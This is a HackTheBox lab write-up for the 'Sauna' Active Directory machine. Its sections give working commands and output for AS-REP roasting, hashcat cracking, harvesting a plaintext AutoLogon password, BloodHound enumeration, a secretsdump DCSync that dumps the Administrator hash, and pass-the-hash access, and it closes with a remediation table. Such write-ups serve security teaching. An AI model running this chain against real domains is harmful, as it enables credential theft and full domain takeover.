# Sauna — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.95.180 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/01-machine-card.png)

## Summary

**Sauna** is a HackTheBox machine built around a Kerberos pre-authentication weakness on an Active Directory service account, whose password is recovered through an offline attack. The resulting foothold's registry holds a plaintext AutoLogon credential for a second service account that carries direct replication rights over the domain object, letting a DCSync attack recover the Administrator password hash.

**Attack chain:** AS-REP Roasting fsmith → AutoLogon credentials for svc_loanmgr → DCSync via GetChanges/GetChangesAll → Administrator

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.95.180

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Egotistical Bank :: Home
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-11 13:05:29Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-11T13:05:35
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: 6h59m54s
```

The open ports identified the target as an Active Directory domain controller for `EGOTISTICAL-BANK.LOCAL`, named `SAUNA`, running IIS 10.0 with a page titled Egotistical Bank :: Home, with SMB signing enabled and required.

## 2. AS-REP Roasting — Cracking fsmith's Hash

`kerbrute` was used to enumerate valid usernames in the domain.

```
kerbrute userenum -d EGOTISTICAL-BANK.LOCAL --dc 10.129.95.180 xato-net-10-million-usernames.txt

[+] VALID USERNAME:       administrator@EGOTISTICAL-BANK.LOCAL
[+] VALID USERNAME:       hsmith@EGOTISTICAL-BANK.LOCAL
[+] VALID USERNAME:       Administrator@EGOTISTICAL-BANK.LOCAL
[+] VALID USERNAME:       fsmith@EGOTISTICAL-BANK.LOCAL
```

The resulting username list was checked with `impacket-GetNPUsers` for accounts with Kerberos pre-authentication disabled.

```
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile users.txt -no-pass -dc-ip 10.129.95.180 -request

[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hsmith doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:9ac10b9696bf8c08fedc35df86b43844$a999c3f33181900bf3ed1d6c0c2a9895697502cee20229f396994859fb44f857697d0bd0c9fd2f2908b280cd1583f8c6c05a769e6b0f8af10a2b9f5df229e843b6f150ed5410ca07327d27928df1cf47342fb9b1fb681337fd72434b6e1f40d93b2727493502bdedd7bbd1998b3d7a68331ec9fa197d74a605cf06854d26fa94f8e527bf3d8fd026ebbfc27295802f6fbb5e9e465c1672aa5c108446cadf553d614d9025c7bcf91711a2ba7815862535ad0356823fbeaf6e5b9ba7c9ffe4600dedec27be5d36c9356195294916abe74f398023e4c8ff0b2fa06dc2039fff49edc2cdfe1c5d956cfbc161c898966cbd6619825bd8f81c48047b693bb141819182
```

`fsmith` was the only account vulnerable to AS-REP Roasting. The hash was identified and cracked with `hashcat`.

```
hashcat --identify hash.txt

      # | Name                                                       | Category
  ======+============================================================+======================================
  18200 | Kerberos 5, etype 23, AS-REP                               | Network Protocol
```

```
hashcat -a 0 -m 18200 hash.txt /usr/share/wordlists/rockyou.txt

$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:9ac10b9696bf8c08fedc35df86b43844$a999c3f33181900bf3ed1d6c0c2a9895697502cee20229f396994859fb44f857697d0bd0c9fd2f2908b280cd1583f8c6c05a769e6b0f8af10a2b9f5df229e843b6f150ed5410ca07327d27928df1cf47342fb9b1fb681337fd72434b6e1f40d93b2727493502bdedd7bbd1998b3d7a68331ec9fa197d74a605cf06854d26fa94f8e527bf3d8fd026ebbfc27295802f6fbb5e9e465c1672aa5c108446cadf553d614d9025c7bcf91711a2ba7815862535ad0356823fbeaf6e5b9ba7c9ffe4600dedec27be5d36c9356195294916abe74f398023e4c8ff0b2fa06dc2039fff49edc2cdfe1c5d956cfbc161c898966cbd6619825bd8f81c48047b693bb141819182:Thestrokes23
```

## 3. Initial Access as fsmith

The cracked credentials authenticated over WinRM:

![Initial shell as fsmith](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/02-evil-winrm-fsmith.png)

![User target file](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/03-user-flag.png)

## 4. WinPEAS Enumeration — AutoLogon Credentials for svc_loanmgr

With a foothold as `fsmith`, `winPEAS` was run on the target and surfaced a plaintext AutoLogon credential cached in the `Winlogon` registry key.

```
DefaultDomainName             :  EGOTISTICALBANK
DefaultUserName               :  EGOTISTICALBANK\svc_loanmanager
DefaultPassword               :  Moneymakestheworldgoround!
```

The username in the registry differs slightly from the real domain account, `svc_loanmgr`. `BloodHound` data was collected using this account to evaluate its privileges.

```
bloodhound-python -u svc_loanmgr -p 'Moneymakestheworldgoround!' -d EGOTISTICAL-BANK.LOCAL -ns 10.129.95.180 -c all --zip

INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: egotistical-bank.local
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (SAUNA.EGOTISTICAL-BANK.LOCAL:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: SAUNA.EGOTISTICAL-BANK.LOCAL
INFO: Testing resolved hostname connectivity dead:beef::5949:5562:5d41:d27f
INFO: Trying LDAP connection to dead:beef::5949:5562:5d41:d27f
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: SAUNA.EGOTISTICAL-BANK.LOCAL
INFO: Testing resolved hostname connectivity dead:beef::5949:5562:5d41:d27f
INFO: Trying LDAP connection to dead:beef::5949:5562:5d41:d27f
INFO: Found 7 users
INFO: Found 52 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: SAUNA.EGOTISTICAL-BANK.LOCAL
INFO: Done in 00M 17S
INFO: Compressing output into 20261211031657_bloodhound.zip
```

Analysis showed that `svc_loanmgr` holds `GetChanges` and `GetChangesAll` rights directly over the domain object, equivalent to full directory replication rights.

![BloodHound DCSync path](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/04-bloodhound-dcsync-path.png)

## 5. Privilege Escalation to Administrator

With DCSync rights confirmed for `svc_loanmgr`, `secretsdump` was used to pull the domain's NTDS secrets remotely.

```
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr:'Moneymakestheworldgoround!'@10.129.95.180

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e:::
```

The access-denied error shows the local registry method was blocked, so `secretsdump` fell back to the `DRSUAPI` method, the one that actually performs the DCSync operation. Only the `Administrator` hash was needed. It authenticated over WinRM directly via pass-the-hash:

![Administrator shell via Evil-WinRM](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/05-evil-winrm-administrator.png)

![Root target file](https://github.com/kaskamilla/htb-writeups/blob/main/Sauna/images/06-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| `fsmith` had Kerberos pre-authentication disabled, allowing AS-REP Roasting against a weak password. | Enforce Kerberos pre-authentication on all accounts and apply strong, randomly generated passwords to service accounts. |
| A plaintext AutoLogon credential for `svc_loanmgr` was left cached in the `Winlogon` registry key, readable by any local user. | Never configure AutoLogon with a plaintext password in the registry; use a managed credential solution instead. |
| `svc_loanmgr` held `GetChanges` and `GetChangesAll` rights directly over the domain object, letting it perform a DCSync attack. | Restrict directory replication rights to `Domain Controllers` and `Domain Admins` and monitor ACL changes on the domain object. |
